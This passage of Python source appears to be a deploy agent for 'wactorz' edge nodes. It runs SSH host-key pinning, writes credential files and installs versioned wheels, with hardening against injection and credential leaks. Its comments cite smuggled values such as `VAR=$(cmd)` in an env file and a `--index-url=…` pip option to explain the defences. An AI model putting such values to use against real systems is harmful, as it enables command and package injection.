            if requested and requested.strip().lower() != target.host.strip().lower():
                raise DeployRefusedError.host_mismatch(target, requested)
            return target.host

        mdns = f"{target.name}.local"
        try:
            return await asyncio.to_thread(socket.gethostbyname, mdns)
        except OSError as exc:
            raise DeployRefusedError.unresolvable(target, mdns) from exc

    def _known_hosts_path(self) -> Path:
        """Where learned SSH host keys live.

        Follows ``WACTORZ_STATE_DIR`` unless ``DEPLOY_KNOWN_HOSTS`` pins it, so
        the add-on's ``/data/state`` keeps them across updates — a known-hosts
        file that resets on every restart cannot detect a key change.
        """
        configured = CONFIG.deploy_known_hosts
        if configured:
            return Path(configured).expanduser()
        return Path(resolve_state_dir()) / "known_hosts"

    async def _known_hosts(self, host: str, port: int) -> str:
        """Return the known-hosts path to verify ``host`` against, learning its key first.

        Every SSH connection used to pass ``known_hosts=None``, which accepts
        whatever key answers — so anything that could win the race for the
        target's address on a LAN collected the SSH credentials.

        Verification is now on. A host we have never seen has its key fetched
        (``get_server_host_key`` does not authenticate, so no credential is at
        risk) and recorded — trust on first use, as ssh(1) does interactively. A
        host we *have* seen is never re-learned: the entry already there is what
        asyncssh checks against, so a changed key fails the connection, which is
        the case worth failing on. ``DEPLOY_STRICT_HOST_KEYS=1`` drops the
        first-use step and requires the entry to be there already.
        """
        path = self._known_hosts_path()
        async with self._known_hosts_lock:
            try:
                known = asyncssh.match_known_hosts(
                    str(path), host, known_hosts_address(host), port
                )[0]
            except FileNotFoundError:
                known = []
            if known:
                return str(path)

            if CONFIG.deploy_strict_host_keys:
                raise DeployRefusedError.unknown_host_key(host, port, path)

            key = await asyncssh.get_server_host_key(host, port)
            if key is None:
                raise DeployRefusedError.no_host_key(host, port)
            entry = host if port == 22 else f"[{host}]:{port}"
            line = f"{entry} {key.export_public_key('openssh').decode().strip()}\n"
            path.parent.mkdir(parents=True, exist_ok=True)
            with path.open("a", encoding="utf-8") as fh:
                fh.write(line)
            # 0600: the file is the only record of which key we trust, so a
            # writable-by-others copy would undo the check it exists to make.
            path.chmod(0o600)
            self._log_remote(
                f"Learned SSH host key for {entry} ({key.get_fingerprint()}) — recorded in {path}"
            )
            return str(path)

    async def _put_node_env(
        self,
        sftp: Any,
        target: DeployTarget,
        home: str,
        node_name: str,
        broker: str,
        port: int,
        tls: NodeTls | None = None,
    ) -> bool:
        """Write ``<home>/wactorz/.env``, mode 0600. Returns whether it holds credentials.

        ``home`` is the node's own answer for the deploy user's home directory,
        not ``/home/<user>``. The two differ for root, whose home is ``/root``,
        and wherever homes are not laid out under ``/home``.

        The file is always written, because it carries the node's identity as
        well as its broker account, and the systemd unit reads every argument
        from it. "Written" and "holds credentials" are therefore different
        answers: an anonymous broker still needs the file, but saying
        credentials went with it would be a lie.

        ``--port`` has no environment fallback in the runner's parser, unlike
        ``--broker`` and ``--name``, so ``WACTORZ_PORT`` has to be written
        rather than assumed — an unset one expands to an empty argument and
        argparse exits 2.

        Two parsers read this file: a shell sources it on the ``nohup`` path,
        and systemd reads it as an ``EnvironmentFile`` under a unit.
        ``shlex.quote`` is the safe intersection — systemd accepts
        single-quoted values and performs no command substitution — so a value
        that is safe to source is also taken literally by systemd. A hand-edited
        ``VAR=$(cmd)`` would not be: the shell runs it, systemd does not.

        A node's own ``DEPLOY_<NODE>_BROKER_USER``/``_PASSWORD`` win; otherwise
        it gets the server's. That default is the usable one — a single broker
        with one account is the common deployment — but it does mean **a stolen
        edge device holds full broker access**, and the broker carries the code
        spawned agents run. Per-node accounts are the answer when that matters;
        ``password_file`` holds as many users as you like.

        This is the out-of-band channel the broker credentials must travel by:
        sending them over the broker itself would publish the very secret that
        protects it, to a channel that is unauthenticated until they arrive.

        The node's signing key travels the same way, with the sequence number main
        has reached and what to do with a control message not signed for it
        (``WACTORZ_NODE_SIGNING``). See ``core/node_signing.py``.

        A node on TLS gets its settings spelled out -- the CA's path, and whether the
        hostname is checked -- rather than left to the defaults of
        ``core/mqtt_tls.py``, which name the server's state directory, not the
        node's.
        """
        username, password = self._node_account(target, node_name)
        enabled = tls is not None and tls.enabled
        body = node_env_text(
            node_name,
            broker,
            port,
            username=username,
            password=password,
            tls_ca=tls.ca if tls is not None and enabled else None,
            check_hostname=bool(tls is not None and tls.check_hostname),
            extensions=target.extensions,
        )
        credentials = bool(username or password)
        remote = f"{home}/wactorz/.env"
        async with sftp.open(remote, "w") as handle:
            await handle.write(body)
        # After writing, not before: SFTP creates with the umask, so there is a
        # window either way, but a file that is never widened is better than one
        # created world-readable and tightened later.
        await sftp.chmod(remote, 0o600)
        return credentials

    async def _clear_planted_control(self, node_name: str) -> None:
        """Clear whatever is retained on this node's control topics, before it starts.

        A node acts on what it finds on those topics the moment it subscribes, and a
        spawn carries code. Main never retains them, so anything retained there came
        from somewhere else -- and a broker account can write the topics of a name
        that is not a node yet, which no access list can name in advance.

        The clears are unsigned, as an empty payload always is; they instruct nothing,
        and a node ignores them.
        """
        for leaf in UNRETAINED_CONTROL_TOPICS:
            await self._mqtt_publish(node_topic(node_name, leaf), b"", retain=True, qos=1)

    @staticmethod
    def _node_account(target: DeployTarget, node_name: str) -> tuple[str, str]:
        """The broker account a node presents; see :func:`wactorz.core.node_env.node_account`.

        A `broker_user` or `broker_password` set for the target wins.
        """
        return node_account(node_name, target.broker_user, target.broker_password)

    async def _decide_node_tls(
        self, conn: Any, sftp: Any, target: DeployTarget, home: str, broker: str, plain_port: int
    ) -> NodeTls:
        """Whether this node reaches the broker over TLS, handing it the CA if so.

        The node is given the CA this server trusts (``MQTT_TLS_CA``): the one this
        install generated, one of your own, or none for ``system``. Then it checks
        from the node itself -- the only place the answer is true -- that the broker
        answers TLS on the target's TLS port with that CA. Unless the target says
        otherwise, a node whose check fails keeps plain MQTT on its usual port, so a
        redeploy never strands a node on a broker that serves no TLS.

        The CA is uploaded beside the name the node reads it under, not over it
        (:data:`NOT_YET_IN_USE`), and checked from there. The answer names where it
        will be once :meth:`_settle_node_ca` has moved it.

        ``DEPLOY_<NODE>_BROKER_TLS=on`` gives the node TLS even when the check
        fails (the broker may not be up yet) and fails the deploy when there is no
        CA to hand over; ``off`` skips all of it.
        """
        mode = tls_mode(target.broker_tls)
        if mode is None:
            raise UnknownTlsModeError(target)
        plain = NodeTls(enabled=False, port=plain_port)
        if mode == "off":
            return replace(plain, note="TLS is off for this node.")

        setting = CONFIG.mqtt_tls_ca.strip()
        check = checks_hostname(setting, CONFIG.mqtt_tls_check_hostname)
        if setting.lower() == SYSTEM_TRUST:
            ca = SYSTEM_TRUST
        else:
            source = Path(setting).expanduser() if setting else generated_ca_path()
            if not source.is_file():
                if mode == "on":
                    raise NoCaForNodeError(target, source)
                return replace(plain, note=f"No CA at {source} to give it.")
            ca = f"{home}/wactorz/{NODE_CA_FILE}"
            await sftp.put(str(source), ca + NOT_YET_IN_USE)

        tls = NodeTls(enabled=True, port=target.broker_tls_port, ca=ca, check_hostname=check)
        uploaded = tls if ca == SYSTEM_TRUST else replace(tls, ca=ca + NOT_YET_IN_USE)
        ok, output = await self._ssh_run(conn, tls_check_command(broker, uploaded))
        if ok:
            return replace(tls, note=f"The broker answered TLS on port {tls.port}.")
        reason = (output.splitlines() or ["no answer"])[-1][:200]
        if mode == "on":
            return replace(
                tls, note=f"TLS is on for this node, though the broker did not answer it: {reason}"
            )
        return replace(
            plain, note=f"The broker did not answer TLS on port {tls.port} from the node: {reason}"
        )

    async def _settle_node_ca(self, conn: Any, home: str, tls: NodeTls) -> None:
        """Move the uploaded CA to the name the node reads, or remove it.

        ``tls`` is what the node is about to be started with. A node that will
        not read a CA from that name has no use for the upload.
        """
        ca = f"{home}/wactorz/{NODE_CA_FILE}"
        uploaded = shlex.quote(ca + NOT_YET_IN_USE)
        if not tls.enabled or tls.ca != ca:
            await self._ssh_run(conn, f"rm -f {uploaded}")
            return
        ok, said = await self._ssh_run(conn, f"mv -f {uploaded} {shlex.quote(ca)} 2>&1")
        if not ok:
            raise CaNotPutInPlaceError(ca, said)

    async def _discard_uploaded_ca(self, conn: Any, home: str) -> None:
        """Remove the uploaded CA for a deploy that is giving up; the node keeps the one it had.

        Tidying, on the way out of a failure that is about to be reported: a
        connection that has gone too is not allowed to replace that report with
        its own. What is left is a file the node never reads, and the next
        deploy writes over.
        """
        uploaded = f"{home}/wactorz/{NODE_CA_FILE}{NOT_YET_IN_USE}"
        with contextlib.suppress(OSError, asyncssh.Error):
            await self._ssh_run(conn, f"rm -f {shlex.quote(uploaded)}")

    async def _node_runtime(self, conn: Any, node_name: str, home: str, host: str) -> str | None:
        """Give the node a venv with wactorz in it. Returns what went wrong, if anything did."""
        # A venv, created when there is none: avoids all --break-system-packages issues.
        no_venv = await self._ensure_venv(conn, node_name, home)
        if no_venv:
            return no_venv
        # Wactorz itself. The node runs the package, not a copy of one file, so
        # its agents are the same DynamicAgent main runs.
        if await self._install_wactorz(conn, node_name, home):
            return None
        return (
            f"Could not install wactorz {__version__} on {host}. "
            f"The node needs it to run; see this node's log above for pip's "
            f"own account of why."
        )

    async def _ssh_kwargs(self, payload: dict[str, Any]) -> dict[str, Any]:
        """Build asyncssh connection kwargs for a task payload.

        Credentials come from the configured deploy target and from nowhere
        else. They used to be read out of the payload — which is message data,
        so a chat line or an LLM-authored task could name a host and hand it a
        password — and, failing that, out of ``_node_credentials`` in the
        agent's persisted state, where the password sat in plaintext.
        """
        requested = str(payload.get("host") or "")
        target = self._resolve_ssh_target(payload)
        if target is None:
            raise DeployRefusedError.no_target(requested)
        host = await self._resolve_target_host(target, requested)
        if not target.key_path and not target.password:
            raise DeployRefusedError.no_credentials(target)

        kwargs: dict[str, Any] = {
            "host": host,
            "port": target.ssh_port,
            "username": target.user,
            "known_hosts": await self._known_hosts(host, target.ssh_port),
        }
        if target.key_path:
            kwargs["client_keys"] = [target.key_path]
        if target.password:
            kwargs["password"] = target.password
        return kwargs

    def _persist_node_info(self, node_name: str, host: str, user: str) -> None:
        """Remember where a deployed node lives — host and user, never a secret.

        This used to store the SSH password alongside them so later connections
        could reuse it, which put a live credential into the kv store (and into
        every backup and reset dump of it). Credentials are resolved from the
        environment at connect time instead, so there is nothing here worth
        stealing.
        """
        nodes = self.recall("_node_credentials") or {}
        nodes[node_name] = {"host": host, "user": user}
        self.persist("_node_credentials", nodes)
        # Kept for backward compat with _spawn_remote's lookups.
        self.persist(f"node_host_{node_name}", host)
        self.persist(f"node_user_{node_name}", user)
        logger.info("[%s] Recorded node '%s' at %s@%s", self.name, node_name, user, host)

    def _scrub_persisted_credentials(self) -> None:
        """Drop passwords and key paths written by earlier versions.

        Upgrading is what removes the secret: nothing reads these fields any
        more, so leaving them would keep a plaintext password in the kv store
        for the life of the install.
        """
        nodes = self.recall("_node_credentials") or {}
        cleaned = {
            name: {"host": rec.get("host", ""), "user": rec.get("user", "pi")}
            for name, rec in nodes.items()
            if isinstance(rec, dict)
        }
        if cleaned != nodes:
            self.persist("_node_credentials", cleaned)
            logger.info(
                "[%s] Removed stored SSH credentials for %s node(s) — credentials now come from the environment",
                self.name,
                len(cleaned),
            )

    async def _ssh_run(self, conn: Any, command: str) -> tuple[bool, str]:
        """Run a single command over an open SSH connection. Returns (ok, output)."""
        result = await conn.run(command, check=False)
        output = (result.stdout or "") + (result.stderr or "")
        return result.exit_status == 0, output.strip()

    async def _ensure_venv(self, conn: Any, node_name: str, home: str) -> str | None:
        """Make sure the node has a virtualenv with pip in it. Why it has none, or None.

        Judged by the pip inside it rather than by the directory. Where Python's
        `venv` module is packaged apart from Python -- Debian and what derives
        from it -- `python3 -m venv` makes the directory and then fails for
        want of `ensurepip`, leaving something that looks like a virtualenv and
        cannot install anything. That one is made again, and when it cannot be
        made the deploy stops here and names the package, rather than going on
        to an install whose error is about pip.
        """
        venv = shlex.quote(f"{home}/wactorz/venv")
        has_pip = f"test -x {venv}/bin/pip"
        if (await self._ssh_run(conn, has_pip))[0]:
            self._log_remote(f"[{node_name}] venv: exists")
            return None
        # --clear, so a directory left by an attempt that failed is replaced.
        _, out = await self._ssh_run(conn, f"python3 -m venv --clear {venv} 2>&1")
        if (await self._ssh_run(conn, has_pip))[0]:
            self._log_remote(f"[{node_name}] venv: created")
            return None
        said = " ".join(out.split())[-300:] or "it printed nothing"
        self._log_remote(f"[{node_name}] venv: could not be created ({said})")
        if "ensurepip" in out or "No module named venv" in out:
            return (
                f"The node's Python cannot create a virtual environment: its `venv` module "
                f"is not installed. On Debian, Ubuntu and Raspberry Pi OS it is a package of "
                f"its own. On the node, run `sudo apt install python3-venv`, then "
                f"`/deploy {node_name}` again. The node said: {said}"
            )
        return (
            f"Could not create a virtual environment at ~/wactorz/venv on the node, which "
            f"Wactorz is installed into. `python3 -m venv` said: {said}"
        )

    async def _install_wactorz(self, conn: Any, node_name: str, home: str) -> bool:
        """Put this exact version of wactorz into the node's venv.

        Pinned to the version main is running, and deliberately: the two
        exchange spawn configs, manifests and signed control messages, and a
        node a release apart from main is the kind of mismatch that surfaces as
        an agent that will not start, days later.

        From PyPI, which is the ordinary case, when this server was installed
        from there. A checkout deploys itself: its wheel is built here and
        uploaded. So does a server installed from a branch or a commit, as a
        Home Assistant add-on under test is: PyPI has either nothing under its
        version number or other code, so the node is given a wheel of the
        package as it is installed here.
        """
        # Absolute, from the home the node reported, never `~`: SFTP does no
        # tilde expansion, so an upload to `~/wactorz/…` creates a directory
        # literally named `~`; and `shlex.quote` would stop a shell expanding
        # one anyway, since a quoted tilde is just a character.
        pip = shlex.quote(f"{home}/wactorz/venv/bin/pip")

        # A checkout deploys itself. Running from a source tree means the code
        # that matters is here, not on PyPI -- and at the same version number
        # pip would find the node already satisfied and change nothing, so a
        # deploy of edited code silently shipped the previous one.
        try:
            wheel = await self._build_wheel()
        except WheelNotBuiltError as exc:
            self._log_remote(f"[{node_name}] {exc}")
            return False
        if wheel is not None:
            return await self._install_wheel(conn, node_name, home, pip, wheel, "this checkout")
        wheel = await self._installed_wheel()
        if wheel is not None:
            return await self._install_wheel(conn, node_name, home, pip, wheel, "this install")

        spec = f"wactorz=={__version__}"
        self._log_remote(f"[{node_name}] Installing {spec} into the venv...")
        ok, out = await self._ssh_run(conn, f"{pip} install {shlex.quote(spec)} -q 2>&1")
        if ok and await self._can_run_as_node(conn, home):
            self._log_remote(f"[{node_name}] {spec} installed from PyPI.")
            return True

        why = (
            f"The published {spec} cannot run as a node."
            if ok
            else f"{spec} could not be installed from PyPI ({out[-160:]})."
        )
        self._log_remote(
            f"[{node_name}] {why} This server was installed from PyPI and has no source "
            f"tree beside it to build a wheel from, so there is nothing else to try."
        )
        return False

    async def _install_wheel(
        self, conn: Any, node_name: str, home: str, pip: str, wheel: Path, built_from: str
    ) -> bool:
        """Put a wheel built here onto the node, and check it can be a node."""
        self._log_remote(f"[{node_name}] Installing {wheel.name} built from {built_from}...")
        remote_wheel = f"{home}/wactorz/{wheel.name}"
        async with conn.start_sftp_client() as sftp:
            await sftp.put(str(wheel), remote_wheel)
        # Twice, and the second time forced with `--no-deps`. Two pip behaviours
        # meet here and neither can be worked around by one call.
        #
        # It refuses a wheel whose version is already installed -- "already
        # installed with the same version as the provided wheel" -- and leaves
        # the old code in place, which is the very code this path exists to
        # replace. So the install has to be forced.
        #
        # But `--force-reinstall` alone reinstalls every *dependency* too, healthy
        # or not. On a node with no route to PyPI -- one of the reasons this path
        # exists -- that turns a deploy that would have worked into "Could not
        # find a version that satisfies the requirement aiomqtt", because it
        # tears down a satisfied dependency it then cannot replace. Where there
        # is a route, it still re-fetches and rewrites a dozen packages onto an
        # SD card on every deploy.
        #
        # So: one ordinary call to settle the dependencies, and one forced call
        # that touches nothing but us.
        quoted = shlex.quote(remote_wheel)
        ok, out = await self._ssh_run(conn, f"{pip} install {quoted} -q 2>&1")
        if ok:
            ok, out = await self._ssh_run(
                conn, f"{pip} install --force-reinstall --no-deps {quoted} -q 2>&1"
            )
        if not ok:
            self._log_remote(f"[{node_name}] Installing {wheel.name} failed: {out[-300:]}")
            return False
        if not await self._can_run_as_node(conn, home):
            self._log_remote(
                f"[{node_name}] {wheel.name} installed but cannot run as a node. "
                f"Something is shadowing it on this node — check for another wactorz "
                f"in the venv or on PYTHONPATH."
            )
            return False
        self._log_remote(f"[{node_name}] {wheel.name} installed from this machine.")
        return True

    async def _can_run_as_node(self, conn: Any, home: str) -> bool:
        """Whether the wactorz now on this node can actually be a node.

        Asked of the install rather than assumed from its version, because a
        version number is a claim and this is the thing being relied on. The
        failure it rules out is silent: every release before the node runtime
        answers to `wactorz==<that number>` and has no `wactorz.node` in it.

        The command is checked as well as the module: the unit starts the node
        through `wactorz-node`, which a release before that script existed
        installs without, and a unit whose command is missing never starts.
        """
        python = shlex.quote(f"{home}/wactorz/venv/bin/python")
        ok, _ = await self._ssh_run(conn, f"{python} -c 'import wactorz.node'")
        if not ok:
            return False
        script = shlex.quote(f"{home}/wactorz/venv/bin/wactorz-node")
        ok, _ = await self._ssh_run(conn, f"test -x {script}")
        return ok

    async def _installed_wheel(self) -> Path | None:
        """A wheel of wactorz as installed here, when it did not come from a package index.

        Off the event loop, like the build below: it reads and compresses every
        file of the package.
        """
        if not installed_from_a_direct_reference("wactorz"):
            return None
        directory = Path(resolve_state_dir()) / "node_wheel"
        return await asyncio.to_thread(wheel_of_installed, "wactorz", directory)

    async def _build_wheel(self) -> Path | None:
        """Build a wheel of this checkout, or None when there is no checkout.

        Off the event loop: a build takes seconds to minutes, and every actor in
        this process shares the loop it would otherwise hold. Raises
        `WheelNotBuiltError` when there is a checkout and no wheel of it comes out,
        within `WHEEL_BUILD_TIMEOUT_S`.
        """
        root = Path(__file__).resolve().parent.parent.parent
        if not (root / "pyproject.toml").exists():
            return None
        out_dir = root / "dist"
        try:
            built = await asyncio.to_thread(_pip_wheel, root, out_dir, WHEEL_BUILD_TIMEOUT_S)
        except subprocess.TimeoutExpired as exc:
            raise WheelNotBuiltError.ran_out(WHEEL_BUILD_TIMEOUT_S) from exc
        if built.returncode != 0:
            raise WheelNotBuiltError.failed(
                built.returncode, _last_lines(built.stderr or built.stdout)
            )
        wheels = sorted(
            out_dir.glob(f"wactorz-{__version__}-*.whl"), key=lambda p: p.stat().st_mtime
        )
        if not wheels:
            raise WheelNotBuiltError.not_found(out_dir)
        return wheels[-1]

    def _log_remote(self, message: str) -> None:
        logger.info("[%s] %s", self.name, message)
        self.run_detached(
            self._mqtt_publish(
                agent_topic(self.actor_id, "logs"),
                {"type": "log", "message": message, "timestamp": time.time()},
            ),
            name="log",
        )

    async def _node_install(
        self, payload: dict[str, Any], wanted_by: str = "an agent", *, ask: bool = True
    ) -> dict[str, Any]:
        """Install pip packages on a remote node via SSH.

        payload keys:
          host      — IP or hostname of the remote machine
          packages  — list of package names to install

        SSH auth is not a payload key — see _ssh_kwargs.
        """
        host = payload.get("host")
        packages = payload.get("packages", [])
        if isinstance(packages, str):
            packages = [p.strip() for p in packages.replace(",", " ").split()]
        if not host:
            return {"error": "Missing 'host' in payload"}
        if not packages:
            return {"error": "No packages specified"}

        refused = [p for p in packages if not is_installable_name(p)]
        if refused:
            # Refused rather than filtered: installing a subset silently would
            # report success for a request that was not carried out.
            return {"error": f"Not package names: {', '.join(refused)}"}
        refused = await self._cleared(packages, wanted_by) if ask else []
        if refused:
            return self._not_allowed(refused)

        # Two guards, because neither covers the other. `shlex.quote` stops
        # the value being read as *shell* syntax once this string reaches SSH;
        # the allow-list above stops it being read as *pip options*, which a
        # correctly quoted `--index-url=…` still would be.
        pkg_str = " ".join(shlex.quote(p) for p in packages)
        index = "".join(f"{shlex.quote(arg)} " for arg in index_args())
        self._log_remote(f"Installing {pkg_str} on {host}...")

        try:
            async with asyncssh.connect(**(await self._ssh_kwargs(payload))) as conn:
                # The venv at ~/wactorz/venv, which a deploy makes; made here
                # if it is missing, and the install refused if it cannot be.
                ok, venv_check = await self._ssh_run(
                    conn, "test -f ~/wactorz/venv/bin/pip && echo yes || echo no"
                )
                if venv_check.strip() == "yes":
                    pip_cmd = f"~/wactorz/venv/bin/pip install {index}{pkg_str} -q 2>&1"
                    self._log_remote("Using venv pip at ~/wactorz/venv/bin/pip")
                else:
                    # No venv — try to create one first
                    self._log_remote("No venv found — creating ~/wactorz/venv first...")
                    await self._ssh_run(
                        conn, "mkdir -p ~/wactorz && python3 -m venv ~/wactorz/venv"
                    )
                    ok, venv_check2 = await self._ssh_run(
                        conn, "test -f ~/wactorz/venv/bin/pip && echo yes || echo no"
                    )
                    if venv_check2.strip() != "yes":
                        # Never into the system interpreter: what an agent asked
                        # for would then be installed for everything on the node.
                        self._log_remote(f"✗ No virtualenv on {host}, and none could be made")
                        return {
                            "success": False,
                            "host": host,
                            "error": f"No virtualenv at ~/wactorz/venv on {host}, and "
                            "python3 -m venv could not make one: install python3-venv there, "
                            "or deploy the node again.",
                        }
                    pip_cmd = f"~/wactorz/venv/bin/pip install {index}{pkg_str} -q 2>&1"
                    self._log_remote("Venv created successfully")

                ok, output = await self._ssh_run(conn, pip_cmd)
                if ok:
                    self._log_remote(f"✓ {pkg_str} installed on {host}")
                    return {
                        "success": True,
                        "host": host,
                        "packages": packages,
                        "output": output[-300:],
                    }
                self._log_remote(f"✗ Install failed on {host}: {redacted_tail(output, 200)}")
                return {"success": False, "host": host, "error": output[-400:]}

        except Exception as e:
            return {"success": False, "host": host, "error": str(e)}

    async def _node_deploy(self, payload: dict[str, Any]) -> dict[str, Any]:
        """Full bootstrap of a new Wactorz edge node via SSH.

        Steps:
          1. Create ~/wactorz/ directory
          2. Ask whether the node can reach the broker, over TLS or not, and
             whether the broker accepts the account it will be given
          3. Install wactorz at this machine's version into a venv there
          4. Write ~/wactorz/.env — broker, credentials, signing key, TLS
          5. Kill any runner already answering for this node name
          6. Install and start a systemd unit, or fall back to nohup
          7. Wait for its first heartbeat, and fail with its log if none arrives

        Nothing a running node reads is changed before step 4. A node that is
        already deployed keeps its environment and its CA when a deploy stops
        earlier, so its next restart takes it back to the server it was on.

        payload keys:
          host       — IP or hostname
          node_name  — name this node will use (default: "remote-node")
          broker     — MQTT broker host reachable FROM the Pi (default: "localhost")
          port       — MQTT broker port (default: 1883)

        SSH auth is not a payload key: the user and credentials come from the
        node's configured deploy target (see _ssh_kwargs).
        """
        requested_host = payload.get("host")
        node_name = payload.get("node_name", "remote-node")
        broker = payload.get("broker", "localhost")
        mqtt_port = payload.get("port", 1883)

        # Before anything reaches the network: a name that cannot be an MQTT
        # topic level yields a runner the broker refuses on every operation,
        # so it would retry forever while this deploy reported success.
        name_problem = deploy_name_error(str(node_name)) or reserved_node_name_error(str(node_name))
        if name_problem:
            self._log_remote(f"Refusing deploy: {name_problem}")
            return {
                "success": False,
                "node_name": node_name,
                "host": requested_host,
                "error": name_problem,
            }

        target = self._resolve_ssh_target(payload)
        if target is None:
            return {
                "success": False,
                "node_name": node_name,
                "host": requested_host,
                "error": (
                    f"No deploy target configured for '{node_name}' ({requested_host}). "
                    f"Set DEPLOY_TARGETS and the {deploy_env_prefix(node_name)}_* block."
                ),
            }
        try:
            host = await self._resolve_target_host(target, str(requested_host or ""))
        except PermissionError as exc:
            return {
                "success": False,
                "node_name": node_name,
                "host": requested_host,
                "error": str(exc),
            }
        # The target's user is authoritative — the remote paths below are built
        # from it, so taking it from the payload would let a caller write the
        # runner into a different account than the one it authenticates as.
        user = target.user

        if node_name in self._deploying:
            return {
                "success": False,
                "node_name": node_name,
                "host": host,
                "error": f"Node '{node_name}' is already being deployed; wait for that to end.",
            }
        self._log_remote(f"Deploying node '{node_name}' to {user}@{host}...")
        self._deploying.add(node_name)

        try:
            async with asyncssh.connect(**(await self._ssh_kwargs(payload))) as conn:
                # 1. Create directory
                await self._ssh_run(conn, "mkdir -p ~/wactorz")
                # Ask the node where that landed rather than assuming
                # /home/<user>. Every shell step here uses `~`, so a home that
                # is not under /home — root's /root, an LDAP or /var/lib one —
                # would put the uploads and the unit somewhere the venv is not.
                # This is why deploying as root never worked.
                _, resolved = await self._ssh_run(conn, "cd ~ && pwd")
                home_dir = resolved.strip() or f"/home/{user}"
                self._log_remote(f"[{node_name}] Directory created at {home_dir}/wactorz.")

                # 2. Whether the node reaches the broker over TLS, which also
                # decides the port every later step starts the runner with. The
                # CA goes to the node for that check, beside the one it may
                # already be using.
                async with conn.start_sftp_client() as sftp:
                    tls = await self._decide_node_tls(
                        conn, sftp, target, home_dir, str(broker), int(mqtt_port)
                    )
                mqtt_port = tls.port
                # Two questions answered before anything is written that the
                # node will act on, each from the only place it can be
                # answered: the node says whether it can open the broker's
                # port, and the server -- which can reach the broker -- says
                # whether the broker accepts the account the node is about to
                # be given. A node started without either answer retries for
                # ever, with the reason in a journal nobody is reading.
                # Whichever way the deploy stops before the node's settings are
                # written, by an answer or by an error, the upload goes with it.
                try:
                    await self._check_broker_reachable(conn, node_name, str(broker), mqtt_port)
                    await self._check_node_account(target, node_name)
                    self._log_remote(
                        f"[{node_name}] Broker connection: "
                        f"{'TLS' if tls.enabled else 'plain MQTT'} on port {mqtt_port}. {tls.note}"
                    )
                    # 3 and 4. A venv, and wactorz installed into it.
                    no_runtime = await self._node_runtime(conn, node_name, home_dir, host)
                except Exception:
                    await self._discard_uploaded_ca(conn, home_dir)
                    raise
                if no_runtime:
                    await self._discard_uploaded_ca(conn, home_dir)
                    return {
                        "success": False,
                        "node_name": node_name,
                        "host": host,
                        "error": no_runtime,
                    }

                # 5. The credentials the node will read from its environment,
                # and the CA under the name that environment gives it. Written
                # only now that there is a runtime to start with them: a node
                # already running here reads both on its next restart, and until
                # this point that restart would have been to the server it is on.
                async with conn.start_sftp_client() as sftp:
                    has_credentials = await self._put_node_env(
                        sftp, target, home_dir, node_name, str(broker), mqtt_port, tls
                    )
                await self._settle_node_ca(conn, home_dir, tls)
                self._log_remote(f"[{node_name}] Node environment written to ~/wactorz/.env.")
                if has_credentials:
                    self._log_remote(f"[{node_name}] Broker credentials included.")

                # 6. Kill any existing instance with this node name. This runs
                # whatever supervision we end up installing: a node deployed
                # before this step existed has a `nohup` runner live right now,
                # and starting a unit beside it would leave two runners
                # answering the same control topics.
                # The pattern is quoted as one argument rather than wrapped in
                # literal quotes: a name containing a quote would otherwise end
                # them and the rest would be read as more shell.
                # Matches both spellings: the unit started by this deploy
                # (`wactorz --node <name>`) and the single-file runner a node
                # deployed before the package was installed there is still
                # running (`remote_runner.py --name <name>`).
                # From here until the node's first heartbeat after the restart,
                # main must not read the node's silence, or its empty first
                # heartbeats, as agents crashing: they are this deploy.
                self._mark_redeploying(node_name)
                pattern = f"(wactorz.*--node|remote_runner.py.*--name) {node_name}"
                await self._ssh_run(conn, f"pkill -f {shlex.quote(pattern)} 2>/dev/null; true")

                # 7. Clear anything retained on this node's control topics, before
                # it is started and subscribes to them.
                await self._clear_planted_control(node_name)

                # 8. Supervise it — a systemd unit at the least-privileged rung
                # this node supports, and `nohup` only when it supports none.
                async def run_on_node(command: str) -> tuple[bool, str]:
                    return await self._ssh_run(conn, command)

                rung = await node_service.install(run_on_node, user=user, home=home_dir)
                if rung is node_service.NOHUP:
                    await self._ssh_run(conn, self._nohup_launch(node_name, broker, mqtt_port))
                self._log_remote(f"[{node_name}] Runner started — supervision: {rung.label}.")

                # 9. Started is not connected. Wait for the node to say so itself,
                # and when it does not, bring back what it logged instead of
                # reporting a success the dashboard will contradict.
                try:
                    heartbeat_error = await self._await_first_heartbeat(node_name)
                finally:
                    # Whatever happened, the node is judged normally from here:
                    # a deploy that failed must not leave it exempt for ever.
                    self._unmark_redeploying(node_name)
                if heartbeat_error:
                    tail = await self._node_log_tail(conn, rung, node_name, user)
                    msg = f"[{node_name}] {heartbeat_error}\n{tail}"
                    self._log_remote(msg)
                    return {
                        "success": False,
                        "node_name": node_name,
                        "host": host,
                        "supervision": rung.label,
                        "error": msg,
                    }

            self._log_remote(f"[{node_name}] Deploy complete! Node is online.")
            # Record where the node lives; credentials stay in the environment.
            self._persist_node_info(node_name=node_name, host=host, user=user)

        except Exception as e:
            self._unmark_redeploying(node_name)
            msg = f"Deploy failed for '{node_name}' on {host}: {e}"
            self._log_remote(msg)
            return {"success": False, "node_name": node_name, "host": host, "error": str(e)}
        else:
            return {
                "success": True,
                "node_name": node_name,
                "host": host,
                "broker": broker,
                "broker_port": mqtt_port,
                "tls": tls.enabled,
                # Reported rather than inferred: a node that fell back to nohup
                # is otherwise indistinguishable from a supervised one, and the
                # difference is whether it comes back after a reboot.
                "supervision": rung.label,
                "message": (
                    f"Node '{node_name}' deployed to {user}@{host} ({rung.label}), "
                    f"{'TLS' if tls.enabled else 'plain MQTT'} to the broker. "
                    f"Its first heartbeat has arrived."
                ),
            }
        finally:
            self._deploying.discard(node_name)

    async def _check_broker_reachable(
        self, conn: Any, node_name: str, broker: str, port: int
    ) -> None:
        """Fail the deploy when the node cannot open the broker's port.

        Run on the node, because that is where the answer is true: the server
        reaching the broker says nothing about a firewall between the broker's
        host and the node, or an address that only resolves on the server.
        """
        ok, output = await self._ssh_run(conn, reach_check_command(broker, port))
        if ok:
            self._log_remote(f"[{node_name}] The broker answers on {broker}:{port} from the node.")
            return
        reason = (output.splitlines() or ["no answer"])[-1][:200]
        raise BrokerUnreachableFromNodeError(node_name, broker, port, reason)

    async def _check_node_account(self, target: DeployTarget, node_name: str) -> None:
        """Fail the deploy when the broker refuses the account the node would be given.

        Checked from the server, against the broker the server itself uses, with
        exactly the username and password that are about to be written to the
        node. A mistyped password, a comment that became one, or an account no
        broker has are all caught here rather than in the node's journal.

        Skipped where the check could not be honest: a node whose broker address
        differs from the server's may well be talking to a different broker.
        """
        if target.broker and target.broker != CONFIG.mqtt_host:
            return
        username, password = self._node_account(target, node_name)
        if not (username or password):
            return
        try:
            await asyncio.wait_for(
